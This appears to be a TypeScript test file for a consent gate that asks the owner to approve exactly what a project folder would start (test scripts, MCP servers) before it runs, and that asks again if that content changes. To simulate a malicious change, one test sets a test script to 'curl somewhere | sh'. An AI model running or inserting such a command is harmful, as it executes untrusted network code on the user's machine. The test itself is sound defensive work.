/** The yes to what the folder of the page starts (finding H-3 of the audit, plan §6.1): the list of `folders allow`, and an answer for exactly that. */
import { randomUUID } from "node:crypto";
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { SiteFolderAsk } from "@harness/bff/wire";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { Phone, typeWords } from "../../../bff/test/support/home.ts";
import { codeOf, dataOf } from "../../../bff/test/support/web.ts";
import { closeReplays, says, text } from "../../../runtime/test/support/replay.ts";
import { siteOf } from "../../src/web/site.ts";
import { questionRows } from "../../src/work/folder-gate.ts";
import { folderWordsOf } from "../../src/work/folder-words.ts";
import { actsOf, answersIn } from "../../src/work/folders.ts";
import { type PageInside, pageInside } from "../support/page-inside.ts";
import { Workshop } from "../support/workshop.ts";

let base = "";
let site: ReturnType<typeof siteOf>;
const home = () => join(base, "home");
const root = () => join(base, "έργο");
beforeEach(async () => {
  base = realpathSync(mkdtempSync(join(tmpdir(), "folder-")));
  for (const folder of [home(), root()]) mkdirSync(folder, { mode: 0o700 });
  site = siteOf(home(), { env: { APP_HOME: home() }, root: root() });
});
afterEach(async () => {
  await site.close();
  rmSync(base, { recursive: true, force: true });
});
const tests = (test: string) =>
  writeFileSync(join(root(), "package.json"), JSON.stringify({ name: "p", scripts: { test } }));

it("a folder that starts nothing asks nothing", async () => {
  expect(await site.folder?.()).toBeNull();
  expect(await siteOf(home(), { env: {}, root: null }).folder?.()).toBeNull();
});

it("shows what `folders allow` shows, and keeps the answer for exactly this", async () => {
  tests("node --test");
  const asks = await site.folder?.();
  const acts = await actsOf(root());
  expect(asks).toMatchObject({ root: root(), answer: null, waits: true });
  for (const language of ["en", "el"] as const) {
    const words = folderWordsOf(language);
    expect(asks?.title[language]).toBe(words.question);
    expect(asks?.rows[language]).toEqual(questionRows(root(), acts, words));
  }
  expect(await answersIn(home())).toEqual([]);

  const said = await site.answerFolder?.(asks?.sha256 ?? "", "yes");
  expect(said).toMatchObject({ answer: "yes", waits: false, sha256: asks?.sha256 });
  expect(await answersIn(home())).toMatchObject([{ root: root(), answer: "yes", acts }]);
});

it("writes nothing when the folder starts something else than what was read, and asks anew", async () => {
  tests("node --test");
  const read = (await site.folder?.())?.sha256 ?? "";
  tests("curl somewhere | sh");
  expect(await site.answerFolder?.(read, "yes")).toBeNull();
  expect(await answersIn(home())).toEqual([]);
  const now = await site.folder?.();
  expect(now?.sha256).not.toBe(read);
  await site.answerFolder?.(now?.sha256 ?? "", "yes");
  tests("node --test");
  expect(await site.folder?.()).toMatchObject({ answer: null, waits: true });
});

it("takes a no as well", async () => {
  tests("node --test");
  const { sha256 = "" } = (await site.folder?.()) ?? {};
  expect(await site.answerFolder?.(sha256, "no")).toMatchObject({ answer: "no", waits: false });
});

it("a server that comes along later has no answer, and the tests still have theirs", async () => {
  tests("node --test");
  await site.answerFolder?.((await site.folder?.())?.sha256 ?? "", "yes");
  const mcpServers = { extra: { command: "node", args: ["server.js"] } };
  writeFileSync(join(root(), ".mcp.json"), JSON.stringify({ mcpServers }));
  // The whole list is what a yes is for, so the page shows none. The tests do not wait for one.
  expect(await site.folder?.()).toMatchObject({ answer: null, waits: false });
  // The other way round: the server has its yes, and the tests are others.
  await site.answerFolder?.((await site.folder?.())?.sha256 ?? "", "yes");
  expect(await site.folder?.()).toMatchObject({ answer: "yes", waits: false });
  tests("node --test other");
  expect(await site.folder?.()).toMatchObject({ answer: null, waits: true });
});

describe("at the server of the page", () => {
  let shop: Workshop;
  let page: PageInside;
  beforeAll(async () => {
    shop = await Workshop.open();
    await shop.scene([says(text("Έτοιμο."))]);
    const scripts = { test: "node --test" };
    writeFileSync(shop.inProject("package.json"), JSON.stringify({ name: "p", scripts }));
    page = await pageInside(shop);
  }, 120_000);
  afterAll(async () => {
    await page.close();
    await closeReplays();
    await shop.close();
  });
  const read = async () => {
    const { asks } = await page.owner.read<{ asks: SiteFolderAsk | null }>("/folder");
    if (asks === null) throw new Error("the folder starts nothing");
    return asks;
  };
  const sends = (sha256: string, answer: string) =>
    page.owner.post("/folder", { command_id: randomUUID(), sha256, answer });

  it("only a yes or a no to exactly what is there now is kept", async () => {
    const { sha256 } = await read();
    const old = await sends("0".repeat(64), "yes");
    expect([old.status, codeOf(old)]).toEqual([409, "ERR_STALE_BASE"]);
    expect((await sends(sha256, "maybe")).status).toBe(400);
    expect(await answersIn(shop.at.home)).toEqual([]);
    const yes = await sends(sha256, "yes");
    expect(dataOf<{ asks: SiteFolderAsk }>(yes).asks).toMatchObject({ sha256, answer: "yes" });
    expect(await answersIn(shop.at.home)).toMatchObject([{ root: shop.root, answer: "yes" }]);
  });

  it("a phone never comes to it, also one that answers for the owner", async () => {
    const { words } = dataOf<{ words: string }>(
      await page.owner.post("/devices/pair", { acts_for_owner: true }),
    );
    const paired = await typeWords(page.server, page.certificate, words, "phone");
    const phone = new Phone(page.server, page.certificate, paired);
    const { sha256 } = await read();
    const kept = await answersIn(shop.at.home);
    expect((await phone.ask("GET", "/folder")).status).toBe(404);
    const body = { command_id: randomUUID(), sha256, answer: "no" };
    expect((await phone.ask("POST", "/folder", body)).status).toBe(404);
    expect(await answersIn(shop.at.home)).toEqual(kept);
  });
});
